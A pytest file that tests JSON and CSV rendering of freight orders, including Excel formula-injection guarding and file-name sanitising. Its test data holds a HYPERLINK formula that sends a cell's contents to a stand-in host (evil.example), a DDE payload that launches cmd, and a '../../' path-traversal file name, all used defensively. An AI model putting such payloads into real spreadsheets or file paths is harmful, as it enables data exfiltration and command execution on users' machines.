"""JSON and CSV outputs, and what render gives every output: its file name and media type."""

from __future__ import annotations

import csv
import io
import json
from decimal import Decimal

import pytest

from sub_qperator.render import build_context, render, render_all
from sub_qperator.render.basic import excel_cell
from sub_qperator.types import OutputDef

LONG_NAME = 'Acme Coatings & Sons "Benelux" Distribution N.V.'
FORMULA = '=HYPERLINK("http://evil.example/?d="&A1,"Open")'


def test_json_round_trips_with_numbers_as_numbers(profile, context, templates):
    file = render(OutputDef(name="json", kind="json"), context, templates_dir=templates)
    assert (file.filename, file.media_type) == ("CD-000123.json", "application/json")
    document = json.loads(file.content)
    values = document["values"]
    assert values["gross_weight_kg"] == 4800 and type(values["gross_weight_kg"]) is int
    assert values["package_count"] == 24 and type(values["package_count"]) is int
    assert (values["load_date"], values["load_time"], values["loading_meters"]) == ("2026-12-14", "08:30", None)
    assert profile.order_model().model_validate(values).model_dump() == context["order"]
    assert document["order_no"] == "CD-000123"
    assert document["profile"] == {"name": "road-freight", "version": 1}
    assert document["created_at"] == "2026-12-12T09:30:00+00:00"
    assert document["master"]["customer_code"]["name"] == LONG_NAME
    assert document["provenance"] == {
        "customer_code": {"source": "directory", "quote": "Acme Coatings", "past_orders": []},
        "load_date": {"source": "mail", "quote": "loading Mon 14.12.", "past_orders": []},
        "office_code": {"source": "history", "quote": "", "past_orders": ["CD-000101", "CD-000099"]},
    }
    assert document["mail"]["received_at"] == "2026-12-11T16:05:00+00:00"


def test_json_decimal_is_a_number(make_context, order, templates):
    context = make_context({**order, "load_indicator": "FTL", "loading_meters": Decimal("13.6")})
    document = json.loads(render(OutputDef(name="json", kind="json"), context, templates_dir=templates).content)
    assert document["values"]["loading_meters"] == 13.6


def test_json_without_mail_or_evidence(profile, order, templates):
    context = build_context(profile, order, directories={}, order_no="CD-1")
    document = json.loads(render(OutputDef(name="json", kind="json"), context, templates_dir=templates).content)
    assert document["mail"] is None and document["provenance"] == {}
    assert document["master"]["customer_code"] == {}


def test_csv_has_a_header_and_one_row_quoted_right(context, order, templates):
    file = render(OutputDef(name="csv", kind="csv"), context, templates_dir=templates)
    assert (file.filename, file.media_type) == ("CD-000123.csv", "text/csv")
    rows = list(csv.reader(io.StringIO(file.content)))
    assert len(rows) == 2
    header, row = rows
    assert header[:2] == ["order_no", "customer_code"] and header[1:22] == list(context["order"])
    assert header[22:27] == [f"customer_code__{name}" for name in ("name", "street", "postcode", "city", "country")]
    assert len(header) == len(row) == 1 + 21 + 4 * 5
    data = dict(zip(header, row, strict=True))
    assert data["goods_description"] == order["goods_description"]
    assert data["customer_reference"] == "PO+4711:A?B'C"
    assert data["customer_code__name"] == LONG_NAME
    assert data["unload_site_code__city"] == "Köln"
    assert (data["load_date"], data["unload_time"], data["loading_meters"]) == ("2026-12-14", "", "")
    assert '"Paint & primer <grade A>, ""Rapid"" drums, it\'s 5+1: mixed lot"' in file.content
    assert not file.content.startswith("\N{BYTE ORDER MARK}")


def test_csv_bom_and_delimiter_options(context, order, templates):
    output = OutputDef(name="csv", kind="csv", options={"bom": "true", "delimiter": ";"})
    content = render(output, context, templates_dir=templates).content
    assert content.startswith("\N{BYTE ORDER MARK}")
    header, row = csv.reader(io.StringIO(content.removeprefix("\N{BYTE ORDER MARK}")), delimiter=";")
    assert dict(zip(header, row, strict=True))["goods_description"] == order["goods_description"]
    tabbed = render(OutputDef(name="csv", kind="csv", options={"delimiter": "tab"}), context, templates_dir=templates)
    assert tabbed.content.startswith("order_no\tcustomer_code\t")
    with pytest.raises(ValueError, match="delimiter"):
        render(OutputDef(name="csv", kind="csv", options={"delimiter": ";;"}), context, templates_dir=templates)


@pytest.mark.parametrize(
    ("options", "guarded"),
    [
        ({"bom": "true"}, True),
        ({"excel_safe": "true"}, True),
        ({}, False),
        ({"bom": "true", "excel_safe": "false"}, False),
    ],
)
def test_csv_for_excel_turns_a_formula_from_a_mail_into_text(make_context, order, templates, options, guarded):
    context = make_context({**order, "goods_description": FORMULA, "loading_meters": Decimal("-12.5")})
    content = render(OutputDef(name="csv", kind="csv", options=options), context, templates_dir=templates).content
    header, row = csv.reader(io.StringIO(content.removeprefix("\N{BYTE ORDER MARK}")))
    data = dict(zip(header, row, strict=True))
    assert data["goods_description"] == ("'" + FORMULA if guarded else FORMULA)
    assert data["loading_meters"] == "-12.5"  # a negative number is no formula


def test_excel_cell_guards_text_that_starts_a_formula_and_never_a_number():
    cells = [
        "-12.5",
        "+7",
        "4800",
        "plain",
        "",
        "-2+3+cmd|' /C calc'!A0",
        "+32 2 555 0101",
        "@SUM(A1:A9)",
        "\t=1",
        "\r=1",
    ]
    assert [excel_cell(cell) for cell in cells] == [
        "-12.5", "+7", "4800", "plain", "",
        "'-2+3+cmd|' /C calc'!A0", "'+32 2 555 0101", "'@SUM(A1:A9)", "'\t=1", "'\r=1",
    ]  # fmt: skip


def test_csv_keeps_the_master_columns_when_a_record_is_missing(make_context, order, templates):
    context = make_context({**order, "load_site_code": "S-NOWHERE"})
    header, row = csv.reader(
        io.StringIO(render(OutputDef(name="csv", kind="csv"), context, templates_dir=templates).content)
    )
    data = dict(zip(header, row, strict=True))
    assert data["load_site_code"] == "S-NOWHERE" and data["load_site_code__name"] == ""


def test_render_all_gives_every_enabled_output(profile, context, templates):
    files = render_all(profile, context, templates_dir=templates)
    assert [(f.filename, f.media_type) for f in files] == [
        ("CD-000123.json", "application/json"),
        ("CD-000123.csv", "text/csv"),
        ("CD-000123.xml", "application/xml"),
        ("CD-000123.edi", "application/edifact"),
    ]
    quiet = profile.model_copy(
        update={"outputs": [o.model_copy(update={"enabled": o.kind == "csv"}) for o in profile.outputs]}
    )
    assert [f.filename for f in render_all(quiet, context, templates_dir=templates)] == ["CD-000123.csv"]


def test_a_file_name_is_one_name_never_a_path(context, templates):
    named = render(
        OutputDef(name="j", kind="json", filename="order {order_no} v1.{ext}"), context, templates_dir=templates
    )
    assert named.filename == "order CD-000123 v1.json"
    escaping = render(
        OutputDef(name="j", kind="json", filename="../../{order_no}.{ext}"), context, templates_dir=templates
    )
    assert "/" not in escaping.filename and "\\" not in escaping.filename and not escaping.filename.startswith(".")
